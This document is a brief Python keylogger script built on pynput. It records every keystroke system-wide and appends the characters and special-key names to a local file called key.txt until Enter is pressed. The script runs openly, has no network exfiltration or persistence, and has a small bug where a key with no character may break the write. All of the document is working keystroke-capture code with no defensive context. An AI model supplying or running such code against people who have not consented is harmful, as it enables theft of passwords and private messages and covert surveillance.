from pynput import keyboard

def on_press(key):
    print(key)

    with open("key.txt", "a") as log:
        # Normal character keys
        if hasattr(key, "char"):
            log.write(key.char)
        else:
            # Special keys
            name = str(key).replace("Key.", "")
            log.write(f"[{name}]")

if __name__ == "__main__":
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    input("Press Enter to stop...\n")
